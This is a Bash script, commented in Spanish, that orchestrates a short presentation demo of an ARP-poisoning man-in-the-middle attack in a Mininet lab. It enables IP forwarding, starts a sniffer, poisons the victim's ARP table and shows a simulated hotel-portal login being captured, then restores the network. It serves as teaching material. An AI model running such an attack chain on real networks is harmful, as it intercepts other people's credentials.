#!/usr/bin/env bash
# run_demo_fast.sh - Demo rápida para presentación (2-3 min).
#
# ANTES de empezar la demo:
#   1. Mininet ya está corriendo: sudo python3 topology/topology.py
#   2. Se han abierto xterms:     mininet> xterm h1 h2 h3
#   3. En h3 ya corre el servidor: python3 server/fake_server.py --port 8080
#
# Este script se ejecuta en h2 y orquesta el ataque en vivo.

set -e

VICTIM_IP="10.0.0.1"
GATEWAY_IP="10.0.0.254"
IFACE="h2-eth0"
SERVER_IP="10.0.0.3"
PORT="8080"

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
ATTACK="$ROOT/attack"
CAPTURE="$ROOT/capture"

SNIFFER_PID=""
POISON_PID=""

cleanup() {
    [[ -n "$POISON_PID"  ]] && kill "$POISON_PID"  2>/dev/null || true
    [[ -n "$SNIFFER_PID" ]] && kill "$SNIFFER_PID" 2>/dev/null || true
    python3 "$ATTACK/restore.py" --target "$VICTIM_IP" --gateway "$GATEWAY_IP" --interface "$IFACE" 2>/dev/null || true
    python3 "$ATTACK/ip_forward.py" disable 2>/dev/null || true
    echo ""
    echo "[✓] Tablas ARP restauradas. Red en estado original."
}
trap cleanup EXIT

# ── PASO 1: estado inicial ───────────────────────────────────────────────────
echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "  ESTADO INICIAL — tabla ARP de la víctima (h1)"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
echo "  (ejecutar en h1)  →  arp -n"
echo ""
echo "  Resultado esperado: vacío o con la MAC REAL del gateway"
echo ""
read -rp "  [INTRO para continuar]" _

# ── PASO 2: lanzar ataque ────────────────────────────────────────────────────
echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "  ATAQUE — activando IP forwarding + sniffer + ARP poison"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"

python3 "$ATTACK/ip_forward.py" enable

python3 "$CAPTURE/sniffer.py" --interface "$IFACE" &
SNIFFER_PID=$!

python3 "$ATTACK/arp_poison.py" \
    --target "$VICTIM_IP" --gateway "$GATEWAY_IP" \
    --interface "$IFACE" --interval 1 --count 30 &
POISON_PID=$!

echo ""
echo "  Esperando 4 s para que el veneno se propague..."
sleep 4

# ── PASO 3: tabla ARP envenenada ─────────────────────────────────────────────
echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "  ARP ENVENENADO — ejecutar en h1:  arp -n"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
echo "  → El gateway (10.0.0.254) ahora apunta a la MAC de h2 (atacante)"
echo ""
read -rp "  [INTRO para simular login de víctima]" _

# ── PASO 4: víctima hace login ───────────────────────────────────────────────
echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "  VÍCTIMA — enviando credenciales al portal del hotel..."
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

# Simula el POST que haría la víctima desde su navegador
curl -s -o /dev/null \
     -X POST "http://$SERVER_IP:$PORT/login" \
     --data "username=juan.garcia%40hotel.com&password=Vacaciones2024!" \
     || echo "[!] curl falló - comprueba que h3 está accesible"

sleep 2

# ── PASO 5: credenciales capturadas ─────────────────────────────────────────
echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "  ↑ Las credenciales aparecen arriba en la ventana del sniffer"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
read -rp "  [INTRO para limpiar y cerrar]" _

# cleanup() se llama automáticamente al salir (trap EXIT)
